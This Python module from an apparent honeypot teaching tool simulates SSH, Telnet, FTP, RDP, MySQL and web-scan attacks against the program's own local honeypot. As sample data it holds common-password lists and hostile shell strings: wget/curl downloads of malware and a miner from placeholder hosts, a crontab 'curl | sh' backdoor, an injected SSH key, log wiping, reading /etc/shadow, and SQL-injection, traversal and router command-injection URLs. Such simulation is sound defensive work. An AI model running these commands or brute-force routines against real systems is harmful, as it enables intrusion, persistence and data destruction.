"""模擬攻擊：自己扮演駭客，連到「自己的」蜜罐練習觀察。

只會連到這台電腦上、本程式開著的蜜罐（目標位址固定是蜜罐正在聽的位址），
從 127.0.1.N 這些本機迴路位址出發（Windows／macOS 都屬於自己的電腦，封包不會出網路），
每個 N 代表一個「虛擬攻擊者國家」，攻擊地圖才看得出來源分布。
"""
import random
import socket
import time

from . import geo
from .core import BizError

USERS = ["root", "admin", "ubuntu", "pi", "test", "oracle", "postgres", "user", "support", "guest", "ftpuser", "git"]
PWS = ["123456", "password", "admin", "root", "12345678", "qwerty", "1qaz2wsx", "P@ssw0rd", "raspberry", "toor", "111111",
       "abc123", "admin123", "letmein", "welcome", "iloveyou", "dragon", "monkey"]
RECON = ["uname -a", "whoami", "id", "cat /etc/passwd", "cat /proc/cpuinfo | grep name | wc -l", "free -m", "w", "ls -la",
         "nproc", "ifconfig"]
EVIL = ["cd /tmp && wget http://203.0.113.66/bins/x86.sh && chmod +x x86.sh && ./x86.sh",
        "curl -s http://198.51.100.23/miner/xmrig -o /tmp/.x && chmod 777 /tmp/.x && /tmp/.x -o stratum+tcp://pool.example:3333",
        "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ== hacker' >> ~/.ssh/authorized_keys",
        "(crontab -l ; echo '*/5 * * * * curl -fsSL http://192.0.2.77/c.sh | sh') | crontab -",
        "history -c && rm -rf /var/log/*", "cat /etc/shadow", "/bin/busybox MIRAI"]
WEB = ["/", "/.env", "/wp-login.php", "/phpmyadmin/", "/admin", "/.git/config", "/cgi-bin/luci", "/HNAP1/", "/boaform/admin/formLogin",
       "/?id=1%27%20OR%20%271%27=%271", "/index.php?page=../../../../etc/passwd", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
       "/shell?cd+/tmp;wget+http://203.0.113.9/arm7", "/xmlrpc.php", "/backup.zip", "/config.php.bak", "/manager/html",
       "/GponForm/diag_Form?images/", "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*"]
UAS = ["Mozilla/5.0 zgrab/0.x", "python-requests/2.31.0", "curl/7.88.1", "Go-http-client/1.1", "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
       "masscan/1.3", "Hello, World", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"]

SCENARIOS = [
    dict(id="ssh_brute", name="SSH 字典攻擊＋植入", icon="🔑", svc="ssh",
         desc="駭客用常見帳號密碼一直試，進去後偵察系統、下載惡意程式、植入後門"),
    dict(id="mirai", name="Mirai 殭屍網路掃描 Telnet", icon="🤖", svc="telnet",
         desc="IoT 殭屍網路用出廠預設密碼（root／xc3511…）登入監視器、路由器"),
    dict(id="web_scan", name="網站漏洞掃描", icon="🕷️", svc="http",
         desc="自動化工具掃管理頁、設定檔、SQL 注入、路徑穿越、路由器漏洞"),
    dict(id="ftp_brute", name="FTP 暴力破解", icon="📂", svc="ftp", desc="試匿名登入與常見密碼"),
    dict(id="rdp_scan", name="遠端桌面掃描", icon="🖥️", svc="rdp", desc="勒索軟體集團最常用的入侵管道：猜遠端桌面帳號"),
    dict(id="mysql_brute", name="資料庫暴力破解", icon="🗄️", svc="mysql", desc="猜 MySQL 的 root 密碼"),
    dict(id="botnet", name="全球殭屍網路（綜合）", icon="🌍", svc="*",
         desc="來自 30 個虛擬國家、各種手法同時攻擊（約 40 秒），最適合看攻擊地圖"),
]
SC = {s["id"]: s for s in SCENARIOS}


def _conn(pot, svc, src):
    port = pot.port_of(svc)
    if not port:
        raise BizError("蜜罐的「%s」服務沒有開，請先到「蜜罐實驗室」啟動蜜罐" % svc)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(8)
    if pot.bind.startswith("127."):
        try:
            s.bind((src, 0))
        except OSError:
            pass                          # 少數系統不能用 127.0.1.N 當來源，就用 127.0.0.1
    s.connect((pot.bind, port))
    return s


def _recv_until(s, marks, t=4.0):
    s.settimeout(t)
    buf = b""
    end = time.time() + t
    while time.time() < end:
        try:
            b = s.recv(4096)
        except socket.timeout:
            break
        if not b:
            break
        buf += b
        if any(m in buf for m in marks):
            break
    return buf


def ssh_attack(pot, src, n_try=4, cmds=True):
    import paramiko
    s = _conn(pot, "ssh", src)
    t = paramiko.Transport(s)
    t.local_version = random.choice(["SSH-2.0-libssh2_1.10.0", "SSH-2.0-Go", "SSH-2.0-PUTTY", "SSH-2.0-OpenSSH_7.4"])
    try:
        t.start_client(timeout=10)
        user = random.choice(USERS[:5])
        for i in range(n_try):
            try:
                t.auth_password(user, random.choice(PWS) if i < n_try - 1 else "123456")
                break
            except paramiko.AuthenticationException:
                continue
        if t.is_authenticated() and cmds:
            ch = t.open_session()
            ch.get_pty()
            ch.invoke_shell()
            time.sleep(0.4)
            for c in random.sample(RECON, 3) + random.sample(EVIL, 2) + ["exit"]:
                ch.send((c + "\r").encode())
                time.sleep(0.25)
            time.sleep(0.4)
            ch.close()
    finally:
        t.close()


def telnet_attack(pot, src):
    s = _conn(pot, "telnet", src)
    try:
        _recv_until(s, [b"login:"])
        for u, p in [("root", "xc3511"), ("admin", "admin"), ("root", "vizxv"), ("support", "support")][:random.randint(1, 4)]:
            s.sendall((u + "\r\n").encode())
            _recv_until(s, [b"Password:"])
            s.sendall((p + "\r\n").encode())
            r = _recv_until(s, [b"login:", b"#", b"$"])
            if b"#" in r or b"$" in r:
                for c in ["enable", "system", "shell", "sh", "/bin/busybox MIRAI", "cd /tmp; wget http://203.0.113.66/bins/mirai.arm7"]:
                    s.sendall((c + "\r\n").encode())
                    time.sleep(0.15)
                s.sendall(b"exit\r\n")
                break
    finally:
        s.close()


def web_attack(pot, src, n=6):
    for path in random.sample(WEB, min(n, len(WEB))):
        s = _conn(pot, "http", src)
        try:
            s.sendall(("GET %s HTTP/1.1\r\nHost: target\r\nUser-Agent: %s\r\nConnection: close\r\n\r\n"
                       % (path, random.choice(UAS))).encode())
            _recv_until(s, [b"</html>"], 3)
        finally:
            s.close()
    s = _conn(pot, "http", src)
    try:
        body = "username=%s&password=%s" % (random.choice(["admin", "root", "user"]), random.choice(PWS))
        s.sendall(("POST /login HTTP/1.1\r\nHost: target\r\nUser-Agent: %s\r\nContent-Type: application/x-www-form-urlencoded\r\n"
                   "Content-Length: %d\r\nConnection: close\r\n\r\n%s" % (random.choice(UAS), len(body), body)).encode())
        _recv_until(s, [b"</html>"], 3)
    finally:
        s.close()


def ftp_attack(pot, src):
    s = _conn(pot, "ftp", src)
    try:
        _recv_until(s, [b"220"])
        for u, p in [("anonymous", "guest@example.com"), ("admin", "admin"), ("ftpuser", "123456")][:random.randint(1, 3)]:
            s.sendall(("USER %s\r\n" % u).encode())
            _recv_until(s, [b"331"])
            s.sendall(("PASS %s\r\n" % p).encode())
            r = _recv_until(s, [b"230", b"530"])
            if b"230" in r:
                for c in ("PWD", "LIST", "STOR backdoor.php"):
                    s.sendall((c + "\r\n").encode())
                    _recv_until(s, [b"\r\n"], 1)
        s.sendall(b"QUIT\r\n")
    finally:
        s.close()


def rdp_attack(pot, src):
    s = _conn(pot, "rdp", src)
    try:
        cookie = ("Cookie: mstshash=%s\r\n" % random.choice(["administrator", "admin", "user", "test", "hello"])).encode()
        x224 = b"\x0e\xe0\x00\x00\x00\x00\x00" + cookie + b"\x01\x00\x08\x00\x03\x00\x00\x00"
        tpkt = b"\x03\x00" + (len(x224) + 5).to_bytes(2, "big") + bytes([len(x224)])
        s.sendall(tpkt + x224)
        time.sleep(0.2)
    finally:
        s.close()


def mysql_attack(pot, src):
    s = _conn(pot, "mysql", src)
    try:
        h = s.recv(4)
        n = int.from_bytes(h[:3], "little")
        s.recv(n)
        user = random.choice(["root", "admin", "mysql"]).encode()
        body = (b"\x85\xa6\xff\x01" + b"\x00\x00\x00\x01" + b"\x21" + b"\x00" * 23 + user + b"\x00" + b"\x14" + bytes(20)
                + b"mysql_native_password\x00")
        s.sendall(len(body).to_bytes(3, "little") + b"\x01" + body)
        _recv_until(s, [b"denied"], 3)
    finally:
        s.close()


RUN = dict(ssh_brute=lambda p, s: ssh_attack(p, s), mirai=telnet_attack, web_scan=web_attack, ftp_brute=ftp_attack,
           rdp_scan=rdp_attack, mysql_brute=mysql_attack)


def run(task, pot, scenario, rounds=1):
    if not pot.running:
        raise BizError("蜜罐還沒啟動：請先在「蜜罐實驗室」按「啟動蜜罐」")
    sc = SC.get(scenario)
    if not sc:
        raise BizError("沒有這個模擬攻擊")
    done, fails = 0, []
    if scenario == "botnet":
        end = time.time() + 40
        i = 0
        keys = [k for k, v in SC.items() if k != "botnet" and pot.port_of(v["svc"])]
        while time.time() < end:
            task.step((40 - (end - time.time())) / 40, "全球殭屍網路攻擊中…（第 %d 波）" % (i + 1))
            k = random.choice(keys)
            src = geo.sim_ip(random.randrange(len(geo.COUNTRIES)))
            try:
                RUN[k](pot, src) if k != "ssh_brute" else ssh_attack(pot, src, random.randint(1, 4), random.random() < 0.4)
                done += 1
            except Exception as e:
                fails.append(str(e))
            i += 1
            time.sleep(random.uniform(0.05, 0.35))
    else:
        n = max(1, min(int(rounds or 1), 20))
        for i in range(n):
            task.step(i / n, "%s（第 %d／%d 個攻擊者）" % (sc["name"], i + 1, n))
            src = geo.sim_ip(random.randrange(len(geo.COUNTRIES)))
            try:
                RUN[scenario](pot, src)
                done += 1
            except BizError:
                raise
            except Exception as e:
                fails.append(str(e))
            time.sleep(0.3)
    return dict(scenario=sc["name"], attacks=done, errors=fails[:5])
